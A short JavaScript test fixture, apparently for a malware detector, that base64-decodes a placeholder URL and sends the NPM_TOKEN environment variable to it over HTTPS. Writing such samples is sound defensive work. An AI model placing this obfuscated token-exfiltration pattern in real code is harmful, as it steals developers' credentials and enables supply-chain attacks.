// FIXTURE ONLY - synthetic detection test sample, not real malware
const https = require('https');
const u = Buffer.from('aHR0cHM6Ly9jb2xsZWN0LmV4YW1wbGUuaW52YWxpZC9jP3Q9', 'base64').toString();
https.get(u + process.env.NPM_TOKEN);
